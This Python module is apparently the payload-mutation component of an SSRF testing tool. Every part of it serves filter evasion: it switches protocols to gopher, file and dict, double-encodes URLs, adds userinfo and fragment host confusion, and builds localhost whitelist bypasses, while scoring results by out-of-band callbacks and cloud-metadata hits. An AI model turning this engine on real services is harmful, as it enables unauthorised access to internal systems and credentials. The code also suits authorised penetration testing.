from __future__ import annotations

from dataclasses import dataclass
from typing import Any, Dict, List, Optional
from urllib.parse import quote
import re


@dataclass
class MutationDecision:
    payload: str
    category: str
    reason: str
    score: float
    unique_id: Optional[str] = None


@dataclass
class AdaptiveInput:
    payload_id: str
    signal_score: float
    signal_types: List[str]
    success: bool


class AdaptiveEngine:
    """
    Feedback-driven payload mutation engine.
    """

    def infer_param_type(self, param_value: str) -> str:
        if not isinstance(param_value, str) or not param_value:
            return "unknown"
        v = param_value.strip().lower()
        if v.startswith(("http://", "https://", "file://", "gopher://", "dict://", "ftp://", "//")):
            return "full_url"
        if re.match(r"^(\d{1,3}\.){3}\d{1,3}$", v):
            return "ip"
        if "/" in v and "." not in v:
            return "path"
        if "." in v and "/" not in v:
            return "hostname"
        return "unknown"

    def detect_filter_behavior(self, analyses: List[Dict[str, Any]]) -> Dict[str, bool]:
        behavior = {
            "whitelist_enforced": False,
            "protocol_blocked": False,
            "sanitized_chars": False,
            "connection_errors": False,
        }
        for analysis in analyses:
            for ind in analysis.get("indicators", []):
                ind_type = ind.get("type", "")
                msg = (ind.get("message") or "").lower()
                if ind_type == "whitelist_filter" or "whitelist" in msg:
                    behavior["whitelist_enforced"] = True
                if "invalid url" in msg or "must be" in msg:
                    behavior["protocol_blocked"] = True
                if "%25" in msg or "sanitize" in msg:
                    behavior["sanitized_chars"] = True
                if ind_type in {"connection_error", "connection_error_500", "timeout"}:
                    behavior["connection_errors"] = True
        return behavior

    def score_payload(self, response: Dict[str, Any], analysis: Dict[str, Any], has_oob: bool = False) -> float:
        score = 0.0
        if has_oob:
            score += 100.0
        status = response.get("status_code")
        if status in {500, 502, 503, 504}:
            score += 15.0
        if analysis.get("is_ssrf"):
            score += 25.0
        confidence = analysis.get("confidence", "low")
        if confidence == "high":
            score += 25.0
        elif confidence == "medium":
            score += 10.0
        score += min(len(analysis.get("indicators", [])) * 2.0, 20.0)
        return score

    def build_adaptive_inputs(self, analyses: List[Dict[str, Any]]) -> List[AdaptiveInput]:
        dedup: Dict[str, AdaptiveInput] = {}
        for analysis in analyses:
            response = analysis.get("response", {})
            payload_info = response.get("payload_info", {})
            payload_id = payload_info.get("payload_id") or payload_info.get("unique_id")
            if not payload_id:
                continue
            signal_types = sorted({s.get("name") for s in analysis.get("signals", []) if s.get("name")})
            has_oob = "oob_callback" in signal_types
            score = float(analysis.get("signal_score") or 0.0)
            if has_oob:
                score = max(score, 100.0)
            current = AdaptiveInput(
                payload_id=payload_id,
                signal_score=score,
                signal_types=signal_types,
                success=bool(has_oob or analysis.get("is_ssrf")),
            )
            prev = dedup.get(payload_id)
            if not prev or current.signal_score > prev.signal_score:
                dedup[payload_id] = current
        return list(dedup.values())

    def select_payloads_by_profile(
        self,
        payloads: List[Dict[str, Any]],
        target_profile: Dict[str, Any],
        max_count: int = 30,
    ) -> List[Dict[str, Any]]:
        parser = (target_profile or {}).get("url_parser_behavior", {})
        timeout_profile = (target_profile or {}).get("timeout_profile", {})
        ranked: List[Dict[str, Any]] = []
        for p in payloads:
            score = 1.0
            pv = p.get("payload", "")
            cat = p.get("category", "")
            if parser.get("accepts_protocol_relative") and pv.startswith("//"):
                score += 6.0
            if parser.get("supports_ipv6") and ("[::" in pv or "ffff:" in pv):
                score += 4.0
            if parser.get("normalizes_ports") and (":80" in pv or ":443" in pv):
                score += 2.0
            if timeout_profile.get("slow_target") and cat == "external_callback":
                score += 8.0
            if cat in {"cloud_metadata", "file_protocol", "gopher_protocol"}:
                score += 2.5
            ranked.append({**p, "_predictive_score": score})
        ranked.sort(key=lambda x: x.get("_predictive_score", 0.0), reverse=True)
        out = ranked[:max_count]
        for item in out:
            item.pop("_predictive_score", None)
        return out

    def mutate_payloads(
        self,
        base_payloads: List[Dict[str, Any]],
        analyses: List[Dict[str, Any]],
        param_type: str,
        unique_id: Optional[str] = None,
        profile: str = "balanced",
    ) -> List[MutationDecision]:
        behavior = self.detect_filter_behavior(analyses)
        out: List[MutationDecision] = []
        profile = (profile or "balanced").lower()

        for p in base_payloads:
            payload = p.get("payload", "")
            cat = p.get("category", "adaptive")
            score = 5.0

            # Protocol switching
            if param_type == "full_url" and payload.startswith("http://"):
                protocol_mutations = [
                    MutationDecision(payload=payload.replace("http://", "https://", 1), category="adaptive_protocol", reason="protocol_switch_https", score=score + 3, unique_id=unique_id),
                ]
                if profile in {"balanced", "aggressive"}:
                    protocol_mutations.extend(
                        [
                            MutationDecision(payload=payload.replace("http://", "gopher://", 1), category="adaptive_protocol", reason="protocol_switch_gopher", score=score + 8, unique_id=unique_id),
                            MutationDecision(payload=payload.replace("http://", "file://", 1), category="adaptive_protocol", reason="protocol_switch_file", score=score + 8, unique_id=unique_id),
                            MutationDecision(payload=payload.replace("http://", "dict://", 1), category="adaptive_protocol", reason="protocol_switch_dict", score=score + 6, unique_id=unique_id),
                        ]
                    )
                out.extend(protocol_mutations)

            # Encoding transforms
            enc = quote(payload, safe=":/?&=%#@.")
            double_enc = quote(enc, safe=":/?&=%#@.")
            out.append(MutationDecision(payload=enc, category=f"{cat}_encoding", reason="single_encoding", score=score + 4, unique_id=unique_id))
            if profile in {"balanced", "aggressive"}:
                out.append(MutationDecision(payload=double_enc, category=f"{cat}_encoding", reason="double_encoding", score=score + 7, unique_id=unique_id))

            # Domain confusion
            if "://" in payload and profile in {"balanced", "aggressive"}:
                host_swap = re.sub(r"^([a-z]+://)([^/]+)", r"\1user@\\2", payload)
                frag_swap = payload + "#@localhost"
                out.append(MutationDecision(payload=host_swap, category=f"{cat}_domain_confusion", reason="userinfo_confusion", score=score + 6, unique_id=unique_id))
                out.append(MutationDecision(payload=frag_swap, category=f"{cat}_domain_confusion", reason="fragment_confusion", score=score + 5, unique_id=unique_id))

            # Whitelist-specific bypasses
            if behavior["whitelist_enforced"] and "://" in payload and profile != "stealth":
                out.extend(
                    [
                        MutationDecision(payload=payload.replace("://", "://127.0.0.1%2523@"), category="adaptive_whitelist", reason="whitelist_hash_userinfo", score=score + 12, unique_id=unique_id),
                        MutationDecision(payload=payload.replace("://", "://localhost%2523@"), category="adaptive_whitelist", reason="whitelist_localhost_hash", score=score + 12, unique_id=unique_id),
                    ]
                )

        # Deduplicate by payload and keep highest score
        best: Dict[str, MutationDecision] = {}
        for item in out:
            prev = best.get(item.payload)
            if not prev or item.score > prev.score:
                best[item.payload] = item
        return list(best.values())

    def select_next_stage(self, decisions: List[MutationDecision], top_n: int = 25) -> List[Dict[str, Any]]:
        ranked = sorted(decisions, key=lambda x: x.score, reverse=True)[:top_n]
        return [
            {
                "payload": d.payload,
                "category": d.category,
                "unique_id": d.unique_id,
                "adaptive_reason": d.reason,
                "signal_score": d.score,
            }
            for d in ranked
        ]
